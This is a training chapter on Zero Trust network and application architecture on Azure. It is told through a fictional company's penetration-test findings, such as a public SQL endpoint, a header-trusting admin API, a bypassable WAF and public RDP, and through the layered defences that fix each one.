---
title: Chapter 5 · Zero Trust network and application architecture
track: Security and Identity
date: 2026-12-02
summary: How VaultPay went from a flat network with a public SQL endpoint and IP-trusted "internal" services to a Zero Trust design where every request carries a verified identity, every data store sits behind a Private Endpoint, and the edge, the gateway, the network and the humans each enforce their own layer.
---

At a wedding, a stranger in a good suit takes a second plate. "And who invited you?" asks the grandmother. The stranger smiles: "But I'm already inside!" After this chapter, you can build a network that asks her question at every door. That's **Zero Trust**: check every request, even from inside.

## Learning objectives

After reading this page, you'll be able to:

- Explain the three Zero Trust principles
- Say what each layer of the design is responsible for
- Keep data services private with Private Endpoints and correct DNS
- Control incoming and outgoing traffic
- Give people access only when they need it

## In short

Zero Trust is one sentence: **never trust a request because of where it came from. Trust it only because of what it can prove.** A packet from `10.0.4.17` proves nothing. Compare a token signed by Microsoft Entra ID.

It was given to a known workload, for this exact API, with this exact role, and has not expired. That proves a lot.

The old model was a castle: a hard wall outside, and easy trust inside. Once you were "in the network", you were a friend. That model fails as soon as one thing inside is taken over.

It might be a developer laptop on the VPN, a library with a backdoor (hidden entry), or a VM with RDP (remote desktop) open to the internet. Now the attacker is a "friend".

Zero Trust replaces the wall with three principles:

1. **Verify explicitly.** Authenticate (check identity) and authorise (check permission) every request. Use every signal you have: user identity, workload identity, device health, location, risk.
2. **Use least-privilege access.** Give each identity the smallest permission for the shortest time. Access given only when needed, and only as much as needed, is better than permanent access.
3. **Assume breach.** Design as if the attacker is already inside. Split the system into parts so one break cannot spread. Encrypt everything. Keep logs so you can see the attacker.

On Azure, these principles become a stack of real controls. Each one does a different job, and none of them replaces the others:

| Layer | Azure control | Its one job |
|---|---|---|
| Edge | **Azure Front Door** with **WAF (DRS 2.2)**, plus **DDoS Protection** | Absorb volume, block known-bad requests, hide origins |
| Gateway | **Azure API Management** with `validate-jwt` or `validate-azure-ad-token`, rate limits | Reject unauthenticated and abusive calls before they reach code |
| Service | **Microsoft.Identity.Web** in every API, **Managed Identity** for every caller | Check the token again, and check this user may touch this object |
| Network | **Private Endpoint**, VNet integration, **NSGs**, **Azure Firewall** | Take data stores off the internet, segment, and control egress |
| Humans | **PIM**, Conditional Access, **Azure Bastion**, JIT | No standing admin, no public management ports |

This chapter takes VaultPay from "the network is the security" to "the network is one layer of five". You will see the exact HTTP requests at each step. You will see the APIM policies, and the Bicep for Private Endpoints, NSGs and a Front Door WAF policy.

You will also get an honest answer to the question everyone asks: **do we need mTLS everywhere?** (Usually not.)

> 🔗 **Deep dive:** the platform side of networking is in the Azure Infrastructure track. For DNS for Private Endpoints, see [Azure Infrastructure Chapter 4](#az-private-endpoints-dns). For hub-and-spoke, firewall and NSG details, see [Azure Firewall: the hub's traffic cop](#az-hub-spoke/h-azure-firewall-the-hub-s-traffic-cop) and [NSGs and ASGs: segmentation inside the spoke](#az-hub-spoke/h-nsgs-and-asgs-segmentation-inside-the-spoke). This chapter is the security architect's view: which control stops which attack, and how they fit together.

## Words you need

| Word | Simple meaning |
|---|---|
| Zero Trust | Check every request. Never trust it because of where it came from |
| Token | A signed, short-lived pass that proves who is calling |
| Workload | A running app, service or job |
| WAF | Web application firewall. It blocks known bad web requests |
| APIM | Azure API Management, the gateway in front of APIs |
| Origin | The real server behind the edge service |
| Private Endpoint | A private network address for an Azure service |
| NSG | Network security group. Allow and deny rules for network traffic |
| Egress | Traffic going out of your network |
| Segmentation | Splitting a network into parts that cannot freely talk |
| mTLS | Both sides show a certificate to each other |
| PIM | Admin rights given only for a short time |
| Bastion | An Azure service for safe remote login to VMs |
| DDoS | A flood of traffic meant to take a service down |
| Penetration test | A hired tester attacks your system and reports what they find |

## The breach or audit failure

The team has worked hard for two months, and it feels safe. Then somebody from outside takes a look.

### Month 3, Monday 08:50: the report nobody wanted

By month 3, VaultPay has fixed a lot.

- Chapter 2 moved the mobile app off ROPC and put the Angular SPA behind a BFF.
- Chapter 3 moved merchants into their own Entra External ID tenant.
- Chapter 4 replaced 140 pipeline secrets with managed identities and workload identity federation.

Sanjay, the CISO, decides it is time for a practice penetration test before the SOC 2 Type II audit period opens.

He hires an outside penetration tester and gives them one week. The first email arrives on Monday morning, after four hours of work. It has four findings. The subject line is "Interim findings, day 1: please read before your 09:00".

The first attachment is a screenshot of a SQL login screen for VaultPay's payments database, taken from a laptop in a café. Sanjay reads it on the train. He is at your desk at 08:50 with his coat still on.

**Finding 1: the payments database is on the internet.** The Azure SQL logical server `vaultpay-sql.database.windows.net` answers on port 1433 from anywhere. Its firewall has two rules: the office IP, and the checkbox **"Allow Azure services and resources to access this server"**.

SQL authentication (password login) is still on, with a login called `payouts_svc`. The tester did not try to guess the password. They did not need to: the point was made.

> **Attacker's view:** "Allow Azure services" does not mean "allow *your* Azure services". It adds a rule that accepts connections from Azure's IP addresses. That includes every VM that anyone can rent with a credit card. I start a VM in my own subscription, and now I am on your allow list.

**Finding 2: the "internal" admin API trusts the network.** VaultPay's `payouts-admin` service lets operations staff raise a merchant's payout limit. Anjali's team built it as "internal only". Its App Service access restrictions allow the office IP and the **`AzureCloud` service tag** (a named list of Azure's IP addresses), so other VaultPay services can call it.

Inside, the code checks one thing: a header called `X-Internal-Caller: true`.

The tester rents a VM in their own Azure subscription. They send `GET /internal/merchants/m_1042/limits` with that header, and get `200 OK` with a JSON body. Then they start a `PUT`. They stop before it is applied, and write: "I could have raised any merchant's payout limit."

**Finding 3: the origin can be reached without the WAF.** VaultPay has Azure Front Door with a WAF policy. But the policy is in **Detection** mode (it only logs), still on DRS 1.1. The App Service origins have public host names that accept traffic from anyone.

The tester sends a SQL injection test straight to `vaultpay-api.azurewebsites.net`. The WAF never sees it.

**Finding 4: the jump box** (a VM used to log in to other machines). A Windows VM called `vm-jump-01` has a public IP with RDP (TCP 3389) open to `0.0.0.0/0` (the whole internet). It has been there "temporarily" for eleven months.

Its local admin password is in a shared password vault that 31 people can open.

```mermaid
flowchart LR
  Net["Internet"] --> AFD["Azure Front Door<br/>WAF in Detection, DRS 1.1"]
  AFD --> App["App Service<br/>public payouts API"]
  Net -->|"bypass"| App
  Net -->|"1433 open"| SQL["Azure SQL<br/>allow Azure services"]
  Rent["Attacker VM in<br/>any Azure subscription"] -->|"AzureCloud tag allowed"| Admin["App Service<br/>payouts-admin"]
  Net -->|"RDP 3389"| Jump["Jump box VM<br/>public IP"]
  App --> SQL
  Admin --> SQL
  Jump --> SQL
```

### Tuesday: "but nothing happened"

Meera, the CTO, asks the fair question first: has anyone really used these holes? The honest answer is "we cannot tell". SQL server diagnostic logs went to a storage account that kept them for 30 days.

App Service HTTP logs were not on for `payouts-admin` at all. The jump box has Windows Security events, but nobody has looked at them since it was built.

Rajesh, the CEO, asks the second question: does this stop the large company deals? Rekha, the compliance and audit manager, answers as an auditor would.

> **Auditor's view:** A QSA (card industry assessor) decides the scope of PCI DSS. The QSA asks one early question. "Which systems store, process or send cardholder data, or can affect their security? Show me how they are separated from everything else."
> If the answer is "it is one flat network", everything on it is in scope.
> PCI DSS v4.0.1 also expects penetration testing to confirm separation controls that you rely on (requirement 11.4.5). Service providers test more often; check the current standard.
> A SOC 2 auditor asks the same thing in other words. How do you limit logical access to production data (CC6.1 and CC6.6 in the common criteria)?

VaultPay uses a payment processor that replaces card numbers with tokens, so its card data environment is small. But payouts move real money to real bank accounts. The ledger holds merchant balances.

The admin API can change payout limits. These are the most valuable things. They share a network, a database server and a trust model with everything else.

### Wednesday: what you write on the whiteboard

You get the room: Sanjay, Meera, Anjali, Vivek from identity, and Amit, who has offered to own the network task list. You write three lines on the whiteboard and leave them there for the rest of the quarter:

1. **No network location is trusted.** An IP address, a VNet or a service tag is a *filter*, never an *identity*.
2. **Every call carries an identity we verify.** Users carry Entra tokens. Services carry managed identity tokens. Partners carry certificates or tokens, and preferably both.
3. **Nothing that holds data has a public endpoint.** Data stores are reached only through Private Endpoints, and outgoing traffic is allowed only to a fixed list.

Then you say the sentence that helps Anjali relax: "This is not about blame. The platform let us build it this way. We are changing the platform so that the safe way is the easy way."

## The protocol and mechanism, step by step

First come three principles, then one layer after the other. Every layer asks a question that only this layer can answer.

> [!IMPORTANT]
> An IP address is a filter, not an identity. Every request still needs a token that you check.

### Never trust, always verify: the hotel keycard

Think of an old office building. You show your badge at reception once, and after that every door inside is open. If someone follows you through the front door, they can walk into the server room.

Now think of a modern hotel. Anyone can enter the lobby. But your key card is checked at the lift, at your floor and at your door.

It opens *your* room, not the next one. It stops working at checkout. If you lose it, reception cancels it and the next tap fails.

No door asks "are you in the building?". The lock asks "is this card valid, for this door, right now?"

That is Zero Trust:

- each door is a **policy enforcement point**;
- the card is a **token**;
- reception is the **identity provider**;
- the rule book behind the desk is the **policy decision point**.

NIST SP 800-207 uses exactly these terms.

The picture has a limit. A hotel has one front desk. VaultPay has two identity providers (workforce and External ID), a payout partner with its own certificates, and 20 services that are both guests and doors. Zero Trust does not need one desk. It needs every door to know which desks it trusts.

**A worked example: Finding 2, before and after.** The tester's rented VM sends `PUT /internal/merchants/m_1042/limits` with `X-Internal-Caller: true`.

| Check | Old model | Zero Trust model |
|---|---|---|
| Where is the caller? | In Azure's IP range, so allowed | Does not matter: APIM and the service do not ask |
| Who is the caller? | Never asked | No token, so 401 at APIM |
| What may they do? | Anything the header implies | Needs `Payouts.Limits.Write`, recent phishing-resistant MFA and an ops console client ID |
| Outcome | 200 OK | 401, logged with the source IP |

> **Boundary check:** Zero Trust decides **who** may do **what**. It does not make a valid user honest. A phished ops admin with a fresh MFA approval still gets through every door. That is why PIM, approvals and alerts sit on top. And "never trust" never means "never cache". A checked token is used again for its lifetime, and that is the window you accept.

**Edge cases and exceptions:**

- **Health probes and platform callers.** Load balancer probes and platform agents cannot carry user tokens. Give them a separate endpoint with no sign-in that returns nothing sensitive. Do not make an exception on the real API.
- **Break-glass accounts.** Emergency admin accounts are left out of some Conditional Access policies on purpose, so that a wrong setting cannot lock everyone out. Keep two, with long random passwords stored offline, and raise an alert on every sign-in.
- **Old systems that cannot present a token.** Put them behind a gateway or adapter. It checks them in another way (a certificate, a private link) and gives them nothing more than they need.

> **Aha!** Zero Trust does not mean "no network controls". It means network controls are **one layer**, not the source of trust. You still use Private Endpoints and NSGs. You just never let them be the *only* thing between an attacker and the data.

### The three principles, mapped to controls

**In plain English:** the three principles are three habits. Check every request properly. Give everyone the least they need, for the shortest time. And build as if someone bad is already inside, so that one break does not become a disaster.

**The everyday analogy:** a bank branch.

- The cashier checks your ID even though you came through the front door (verify explicitly).
- Each cashier's drawer opens with their own key and holds only their cash for the day (least privilege).
- The vault has a time lock, cameras record everything, and a robber who gets one drawer does not get the vault (assume breach).

```mermaid
mindmap
  root((Zero Trust at VaultPay))
    Verify explicitly
      Entra tokens on every call
      APIM token validation
      Service checks again
      Conditional Access and device signals
      Certificates for partners
    Least privilege
      App roles per API
      Data plane RBAC not Owner
      PIM for admins
      JIT for machines
      Egress allow list
    Assume breach
      Private Endpoints only
      Segmented spokes
      Default deny NSGs
      WAF and DDoS at the edge
      Logs to Sentinel
```

Each principle answers a different attacker move:

- **Verify explicitly** answers "I will pretend to be someone I am not." This is spoofing.
- **Least privilege** answers "Once I am someone, I will do more than I should." This is elevation of privilege.
- **Assume breach** answers "Once I am in, I will move sideways and take the data out." This is lateral movement and exfiltration (stealing data out).

You will meet these attacker moves again, as formal STRIDE categories, in [Chapter 6](#sec-threat-modeling).

**A worked example: the four findings, by the principle each broke.**

| Finding | Principle broken | What the fix looks like |
|---|---|---|
| 1. Public SQL with "Allow Azure services" | Assume breach, verify explicitly | Private Endpoint, public access disabled, Entra-only auth |
| 2. Admin API trusts an IP range and a header | Verify explicitly | Token validation with an app role, header stripped |
| 3. Origin reachable without the WAF | Assume breach | Origin locked to VaultPay's Front Door profile |
| 4. Public RDP to a shared-password jump box | Least privilege, assume breach | Bastion, PIM, the VM deleted |

> **Boundary check:** the principles give a direction, not a finish line. No company checks **every** signal on **every** request. The CISA maturity model exists because organisations move through stages. Choose your most valuable things (payouts, the ledger, admin) and make them strict first.

### Identity is the perimeter

In the castle model, the perimeter (outer boundary) was the firewall. In Zero Trust, the perimeter is the **identity on each request**. There are three kinds:

| Identity | Who has it | How it's proven at VaultPay | Chapter |
|---|---|---|---|
| **User** | Merchants, staff | Entra External ID token for merchants, Entra ID workforce token for staff, with MFA and Conditional Access | [Chapter 3](#sec-entra-authz) |
| **Workload** | The 20 .NET services, pipelines | Managed identity tokens, workload identity federation for GitHub Actions | [Chapter 4](#sec-managed-identity) |
| **Device** | Staff laptops, admin workstations | Intune compliance, used as a Conditional Access condition | This chapter, for admin access |

The network still matters. But its job changes. It no longer gives trust. It limits the blast radius (how much damage one break can do). That is a smaller and more honest job.

"So we can throw the firewall away?" asks Amit.

"No, but it's no longer the judge," says Vivek. "It's a fire door now. It doesn't know who you are. It keeps the trouble in one room."

**The everyday analogy:** at an airport, being in the terminal proves nothing. The gate checks your boarding pass and passport, and the crew door needs a crew badge. What matters is the document, not being "inside".

**A worked example: three identities on one action.** When an ops user raises a merchant's payout limit, three identities are checked:

- The **user**: an ops staff member, in the workforce tenant, with the `Payouts.Limits.Write` role turned on through PIM.
- The **device**: an Intune-compliant laptop, which Conditional Access requires for that authentication context.
- The **workload**: the managed identity of the `payouts-admin` service. The Ledger API checks it for its own role.

Remove any one of them and the action fails.

**Edge cases and exceptions:**

- **Devices you do not manage.** Merchants use their own phones and laptops, so you cannot require device compliance. Rely on risk signals, MFA strength and extra checks (step-up) for sensitive actions instead.
- **Shared accounts.** A login used by three people is not an identity, because you cannot tell who did what. Replace it with named accounts, or with a workload identity if it is really a machine.
- **Identities that stay after their job ends.** An app registration for a retired service still holds roles. Review workload identities in access reviews, not only people.

> **Boundary check:** if the identity provider is wrong, everything after it is wrong. A taken-over Entra admin can create access for anyone. Protect identity administration more strictly than anything it guards: PIM, phishing-resistant MFA and only a few admins.

### The request path, hop by hop

Here is what a merchant's "pay out my balance now" request looks like after the redesign. Read it slowly. Each step checks something different, and each check would catch a different attack.

```mermaid
sequenceDiagram
  autonumber
  participant B as Merchant browser via BFF
  participant FD as Azure Front Door WAF
  participant AP as Azure API Management
  participant PA as Payouts API
  participant MI as Managed Identity endpoint
  participant SQL as Azure SQL via Private Endpoint
  B->>FD: POST /api/payouts, Authorization Bearer eyJ..., Idempotency-Key 7f3c
  FD->>FD: DRS 2.2 anomaly score under threshold, rate rule under 60 per minute
  FD->>AP: POST /payouts, adds X-Azure-FDID, X-Azure-ClientIP, X-Forwarded-For
  AP->>AP: check X-Azure-FDID equals our profile ID
  AP->>AP: validate-jwt issuer, aud api://vaultpay-payouts, scp Payouts.Request
  AP->>AP: rate-limit-by-key on the oid claim, 10 per minute
  AP->>PA: POST /payouts over private network, same bearer token
  PA->>PA: JwtBearer validates again, policy checks merchant owns the account
  PA->>MI: GET token for resource database.windows.net
  MI-->>PA: 200 access_token, aud database.windows.net
  PA->>SQL: TDS login with Entra token to vaultpay-sql.privatelink.database.windows.net
  SQL-->>PA: balance row, reservation inserted
  PA-->>AP: 202 Accepted, Location /payouts/po_8812
  AP-->>FD: 202 Accepted
  FD-->>B: 202 Accepted
```

Why does the Payouts API check the token again if APIM already did? Because APIM is a **filter**, not a **guarantee**. Someone may set up a route wrongly, deploy a new API without the policy, or find a way to reach the service privately.

The service must still say no. Defence in depth means each layer is correct on its own.

**A worked example: which hop stops which attack.**

| Attack | Stopped at | How |
|---|---|---|
| A flood of payout requests from a botnet | Front Door | Rate rule and platform DDoS protection |
| A SQL-injection probe in the JSON body | Front Door | DRS 2.2 anomaly score |
| A call that skips Front Door | APIM | `X-Azure-FDID` doesn't match |
| A token for the Ledger API | APIM, then the Payouts API | Audience check |
| Merchant A's token asking about Merchant B's account | Payouts API | Ownership check in code |
| A stolen connection string | Azure SQL | No SQL logins; Entra-only authentication |

**Edge cases and exceptions:**

- **`X-Forwarded-For` is a list, and the client writes the left end.** Anyone can send their own value, and proxies then add to it. Trust only the entry your own edge added, or Front Door's `X-Azure-ClientIP`.
- **Timeouts must fit inside each other.** Each step has its own clock: Front Door, APIM, App Service. If an outer one is shorter, the merchant sees an error while the payout continues. The idempotency key (which makes repeats safe) is what makes a retry safe.
- **One step forgets to log.** If APIM logs the caller and the service does not, an investigation cannot join them. Pass a correlation ID (one ID for the whole request) through every step.

> **Boundary check:** more steps mean more delay and more places to set up wrongly. Each layer must do a **different** job. Two layers doing the same check add cost, not protection.

> **Watch out!** It is fine for APIM to pass the merchant's token to the Payouts API, because the token's audience *is* the Payouts API. It is not fine for the Payouts API to pass that same token to the Ledger API, which has a different audience. That is the "passing the user's token straight through" problem from [Chapter 2](#sec-oauth-flows). Calls to the next service use the service's own managed identity, or On-Behalf-Of when the user's identity really matters.

### The edge: Front Door, WAF DRS 2.2 and DDoS Protection

The edge has three jobs, and only three.

"Does it also check who may ask for a payout?" asks Pooja.

"It can't," says Sanjay. "It sees how many requests come, and what they look like. It doesn't know whose money it is."

**1. Absorb volume.** Azure Front Door is a global edge network. Since May 2026 it uses unicast routing.

DNS sends each user to a nearby point of presence (edge site), chosen from the IP of the client (or their resolver). A request from Leeds arrives at a Microsoft edge site near Leeds. A flood from a botnet is spread over the many sites that its machines resolve to.

Front Door's platform includes DDoS protection at infrastructure level for the traffic it fronts.

For public IPs that are *not* behind Front Door (Azure Firewall's public IPs, the public IP of an APIM inside a VNet), you buy **Azure DDoS Protection**. There are two kinds:

- **DDoS Network Protection**: a plan attached to VNets that covers their public IPs, with rapid response support and cost protection.
- **DDoS IP Protection**: per public IP, cheaper for a few IPs.

Network Protection has a fixed monthly fee in the low thousands of pounds. So check the pricing page before you put it in a business case.

**2. Block known bad requests.** The WAF policy runs Microsoft's **Default Rule Set**. **DRS 2.2** is GA on Front Door (since 17 March 2026) and on Application Gateway (February 2026). It is based on OWASP CRS 3.3.4 plus Microsoft Threat Intelligence rules, at paranoia level 1 (the least strict level) by default.

DRS 2.x uses **anomaly scoring**. Each matching rule adds points. The request is blocked only when the total passes the limit. For example, one small oddity adds a few points and may pass. Several of them together don't.

Add **custom rules** for things the managed set cannot know:

- rate limits on sensitive paths;
- limits by country, if your licence allows only UK and EU merchants;
- blocks on headers your app never uses.

**3. Hide the origin.** A WAF that people can walk around is only for show. The origin must accept traffic *only* from your Front Door profile:

- **Best:** Front Door Premium with a **Private Link origin**. The origin has no public endpoint at all. Check the current list of supported origin types for your backend.
- **Good:** the origin allows only the `AzureFrontDoor.Backend` service tag **and** checks that the `X-Azure-FDID` header matches your profile's ID. The service tag alone is not enough. It covers every Front Door profile in Azure, including an attacker's.

> **Watch out!** Behind Front Door, the client IP your app sees is Front Door's. If you rate-limit by `context.Request.IpAddress` in APIM, all merchants share one limit per edge node. Rate-limit by the identity in the token, or by `X-Azure-ClientIP` (which Front Door sets). Never use a header that a client could set itself.

**The everyday analogy:** a football stadium. Stewards on the roads spread the crowd across many gates (absorb volume). The turnstiles search bags for known banned items (block known bad). Nobody gets in through the players' back door (hide the origin). The picture has a limit: stewards cannot check every ticket's seat number. The edge does not know who owns which payout. That is the service's job.

**A worked example: the tester's probe, after the fix.** The tester sends the same SQL injection test two ways.

- Straight to `vaultpay-api.azurewebsites.net`: the origin now has no public endpoint, so the connection fails.
- Through Front Door: the test matches several SQL injection rules. The anomaly score passes the limit, and the WAF, now in Prevention mode, returns 403.

The WAF log records the rule IDs, which become evidence for Rekha.

**Edge cases and exceptions:**

- **Many merchants behind one IP.** An accounting firm's office, or a mobile company's NAT (address sharing), puts hundreds of users behind one address. A rate rule of 60 per minute per IP can block them all. Keep edge limits loose and put the real per-user limit in APIM.
- **Very large bodies.** The WAF inspects request bodies only up to a size limit, and receipt uploads can be bigger. Check the current limits. Send large uploads straight to storage, with a short-lived, narrow upload URL, not through the WAF.
- **An attacker aims at one edge address.** With unicast routing, a botnet can aim at one point of presence instead of letting DNS spread it. Front Door's platform protection still applies, but do not assume the spreading happens by itself.

> **Boundary check:** the WAF blocks **known shapes** of attack. It cannot see business logic. A correctly formed request for someone else's payout passes every rule. And a WAF is only as good as its tuning. With too many exclusions, it is only for show again.

> 🔗 **Deep dive:** how the rule sets work, anomaly limits and tuning exclusions are in [WAF rule sets: DRS 2.2 and the anomaly score](#az-load-balancing/h-waf-rule-sets-drs-2-2-and-the-anomaly-score). The full Front Door Premium Bicep with a Private Link origin is in [Front Door Premium with a WAF policy and a Private Link origin](#az-load-balancing/h-front-door-premium-with-a-waf-policy-and-a-private-link-origin-bicep).

### DDoS protection can drop real UDP traffic too

A **DDoS attack** floods a public address so that real users can't get through. Protection services filter the flood. "Mitigation worked" means the address stayed up, not that every honest packet arrived.

This matters most for **UDP**, a way of sending data with no connection set-up, used by games, voice and video. With TCP, the service can challenge a sender to prove it is real. With UDP there is no such step. If attack packets look like yours, the only choice may be to limit all traffic to that address. Real users share the limit with the attackers.

Suppose VaultPay ran a UDP feed for card terminals. These steps would help:

- Learn your normal packet rate at busy times, and check whether the protection tier lets you set detection thresholds to match.
- Put a short-lived, signed session tag in each packet, so your first server can cheaply drop packets without one. This doesn't help if the flood fills the link itself.
- Spread users across several protected addresses, so one attack hits fewer of them.
- Let the client switch to another address or to a TCP path when packets stop arriving.
- Know before an attack how to reach expert support, and which tier includes it.

A higher threshold has a cost: more attack traffic reaches your servers before filtering starts.

**How you see it works:** graph the protection metrics for packets in, forwarded and dropped, beside errors seen by real clients. Test only with an approved simulation partner, never with your own improvised flood.

### The gateway: APIM as a policy enforcement point

**The everyday analogy:** the reception desk of an office building. The receptionist checks your visitor pass against today's list. They send away anyone without one. Before you go up, they remove the "VIP" sticker you wrote yourself.

Azure API Management (APIM) is the second door. It is where you reject requests that are correct HTTP but should never reach your code. APIM has two policies for checking tokens:

| Policy | Use it for | Notes |
|---|---|---|
| `validate-azure-ad-token` | Tokens from a **Microsoft Entra ID** workforce tenant: staff tools, service-to-service calls | Simpler: you give the tenant ID, audiences, allowed client app IDs and required claims |
| `validate-jwt` | Tokens from **any** OpenID Connect issuer: Entra External ID, partners, other IdPs | You give the `openid-config` URL, issuers, audiences and claims |

VaultPay uses both:

- `validate-jwt` for merchant traffic (tokens from the External ID tenant, whose issuer is on a `ciamlogin.com` host);
- `validate-azure-ad-token` for the admin API and internal callers (tokens from the workforce tenant).

Here is what the gateway does with three bad requests and one good one:

```mermaid
sequenceDiagram
  participant C as Caller
  participant AP as Azure API Management
  participant E as Microsoft Entra ID
  participant PA as Payouts API
  C->>AP: POST /payouts, no Authorization header
  AP-->>C: 401 Unauthorized, WWW-Authenticate Bearer
  C->>AP: POST /payouts, Bearer token with aud api://vaultpay-ledger
  AP->>E: GET openid-configuration and JWKS, cached after first call
  AP-->>C: 401 Unauthorized, audience not allowed
  C->>AP: POST /payouts, valid token, eleventh call this minute
  AP-->>C: 429 Too Many Requests, Retry-After 34
  C->>AP: POST /payouts, valid token, scp Payouts.Request
  AP->>PA: POST /payouts, X-Internal-Caller header stripped
  PA-->>AP: 202 Accepted
  AP-->>C: 202 Accepted
```

Notice the last step: APIM **removes** any header the backend treats as meaningful, such as the old `X-Internal-Caller`. A gateway that passes on trust headers from clients lets clients decide how much they are trusted.

> **Aha!** A rate limit is not only a defence against floods (DoS). On a payouts API it is also a control against **fraud**. A stolen session that can ask for 10 payouts a minute does less damage than one that can ask for 10,000. Put limits on sensitive business flows (OWASP API6:2023), not only on raw volume.

**Edge cases and exceptions:**

- **A new API without the policy.** Someone publishes an API and forgets the token policy. Put the check in a policy at the product or all-APIs level. In the pipeline, test that every API returns 401 without a token (ZT-02).
- **App-only tokens have no user.** A rate limit keyed on `oid` works for merchants. For app-only callers, key on the client ID (`azp` or `appid`) instead. Otherwise all apps share one limit.
- **Fetching the JWKS (signing keys) fails.** APIM caches signing keys. If Entra's metadata cannot be reached for a while, cached keys keep working. A brand new gateway unit with no cache cannot check tokens. Know which your tier does, and check the docs.

> **Boundary check:** APIM sees the token and the request, not your data. It can enforce "this caller has `Payouts.Request`", never "this merchant owns account 1042". And every call passes through it, so complex policy logic adds delay for everyone.

> 🔗 **Deep dive:** the gateway as a design pattern is in Design Patterns: [Pattern: Gatekeeper](#dp-ops-security/h-pattern-gatekeeper). APIM's wider role (routing, versioning, products) is in Services: [Azure API Management: the reception desk](#services-gateways/h-azure-api-management-the-reception-desk) and [Tokens in every service](#services-gateways/h-tokens-in-every-service).

### Private Endpoints and VNet integration

**The everyday analogy:** a company's internal phone extension. Outsiders call the public switchboard number. Staff dial 4412 and get straight through. Turn off the switchboard and only extensions work. But the staff phone book (DNS) must list the extension. Otherwise people keep calling the switchboard and get no answer.

A **Private Endpoint** is a network interface in *your* subnet, with a private IP from *your* address space. It connects to one specific PaaS (platform service) resource, such as one SQL server, one storage account or one key vault, over **Private Link**.

Traffic never goes over the public internet. Once you set the resource's **public network access** to Disabled, the public endpoint stops accepting connections.

> **Why a Private Endpoint for SQL, and not a service endpoint?** The first finding was a payments database on the internet. A service endpoint costs nothing and needs no DNS, but the public address stays. A Private Endpoint puts an address of your subnet in front of this one server. Then you can close the public door. **I'd change when** the data is unimportant and only one subnet reads it. [Duel in detail](#why-network/h-private-endpoint-or-service-endpoint)

The key part is DNS. Your connection string still says `vaultpay-sql.database.windows.net`, and the TLS certificate is still issued for that name. Azure makes this work with a CNAME chain (name aliases) and a **private DNS zone**:

```mermaid
sequenceDiagram
  participant PA as Payouts API in spoke
  participant DNS as Azure DNS 168.63.129.16
  participant PZ as Private DNS zone privatelink.database.windows.net
  participant PE as Private Endpoint 10.20.3.4
  participant SQL as Azure SQL logical server
  PA->>DNS: A query for vaultpay-sql.database.windows.net
  DNS->>DNS: public answer is CNAME vaultpay-sql.privatelink.database.windows.net
  DNS->>PZ: zone linked to this VNet, look up vaultpay-sql
  PZ-->>DNS: A record 10.20.3.4
  DNS-->>PA: CNAME chain, then A 10.20.3.4
  PA->>PE: TCP 1433 to 10.20.3.4, TLS with SNI vaultpay-sql.database.windows.net
  PE->>SQL: Private Link carries the connection
  SQL-->>PA: TLS server certificate for database.windows.net names, login proceeds
```

The zone may not be linked, or a custom DNS server may not forward to Azure DNS. Then the name resolves to the **public** IP. The connection hits a disabled public endpoint, and you get a confusing "deny public network access" error.

This is the most common Private Endpoint failure. That is why the Azure Infrastructure track gives it a whole chapter.

> 🔗 **Deep dive:** private DNS zones, the DNS Private Resolver and hybrid name resolution are covered in [Azure Infrastructure Chapter 4](#az-private-endpoints-dns). The Services track does the same change for a smaller system in [Step 4: get the data stores off the internet](#services-security/h-step-4-get-the-data-stores-off-the-internet).

**VNet integration** is the other half for App Service and similar platforms. A Private Endpoint gives a resource a private *incoming* address. **VNet integration** gives an App Service a private *outgoing* path.

Its calls leave from a delegated subnet in your VNet. So they can reach Private Endpoints. With all outgoing traffic routed through the VNet, they also go through your UDRs (custom routes) and your firewall.

VaultPay's services use both:

- a Private Endpoint, so APIM can reach them privately;
- VNet integration, so they can reach SQL, Key Vault and Service Bus privately, and their outgoing traffic is controlled.

> **Watch out!** By default, NSGs and UDRs **do not apply** to Private Endpoint traffic. To make them apply, set the subnet's `privateEndpointNetworkPolicies` to `NetworkSecurityGroupEnabled`, `RouteTableEnabled` or `Enabled`. Also, a UDR must be at least as broad as the VNet prefix to override a Private Endpoint's /32 route. `0.0.0.0/0` will not do it.

**A worked example: moving SQL over, in the safe order.**

1. Create the Private Endpoint and its DNS zone group. Public access is still on, so nothing changes yet.
2. From the Payouts API's integration subnet, resolve `vaultpay-sql.database.windows.net`. It must return 10.20.3.4, the private IP.
3. Watch one day of SQL audit logs. Every login should now come from the private range.
4. Only then set public network access to Disabled.

Amit skipped steps 2 and 3 for Key Vault on a Friday afternoon. That is [the war story below](#h-the-private-endpoint-that-resolved-publicly).

**Edge cases and exceptions:**

- **A Private Endpoint can reach anyone's resource.** A workload can create a Private Endpoint to a storage account in an **attacker's** subscription. It can then copy data there privately. Nothing stops this. Limit who can create Private Endpoints. Use Azure Policy to limit which resources they may target.
- **One service, several sub-resources.** A storage account has separate endpoints for blob, file, queue, table and Data Lake (`dfs`). A blob Private Endpoint does not cover `dfs`. Create one for each sub-resource you use.
- **Two zones with the same name.** Say two VNets each link their own `privatelink.database.windows.net` zone. A resource registered in one cannot be seen from the other. Keep one zone per name, linked from the hub.

> **Boundary check:** a Private Endpoint is a network path, not a login check. Anything that can reach the private IP can still try to log in. That is why Entra-only authentication and least-privilege database roles stay on. It also says nothing about data going **out**. That is egress control.

### NSGs, ASGs and segmentation

Segmentation (splitting the network) answers "assume breach". If the merchant portal service is taken over, what can it reach? In a flat network, everything. In a segmented one, only what it needs.

**The everyday analogy:** fire doors in a hospital. They hold a fire in one ward long enough for everyone else to carry on. The doors do not stop the fire starting. They stop it spreading to the whole building.

VaultPay moves to a hub-and-spoke layout (one central network with others connected to it). It has four spokes, each in its own subscription under the Corp landing zone:

```mermaid
flowchart TB
  Hub["Azure Firewall<br/>hub, east-west and egress"]
  Edge["Edge spoke<br/>Azure API Management"]
  Merch["Merchant spoke<br/>portal, invoices, expenses"]
  Pay["Payments spoke<br/>payouts, ledger, bank accounts"]
  Data["Data spoke<br/>reporting, exports"]
  Bastion["Azure Bastion<br/>in hub"]
  Edge -->|"443 to service PEs only"| Merch
  Edge -->|"443 to service PEs only"| Pay
  Merch -->|"via firewall, ledger read API only"| Hub
  Hub -->|"443 allowed"| Pay
  Data -->|"denied by default"| Hub
  Bastion -->|"RDP and SSH to admin subnet only"| Pay
  Pay -->|"egress allow list"| Hub
```

The rules that make it work:

- **Deny by default** inside each NSG, with named allows. Azure's default NSG rules allow all traffic *inside* the VirtualNetwork tag, which includes peered (connected) VNets. So "deny by default" means adding your own deny-all rule above the defaults.
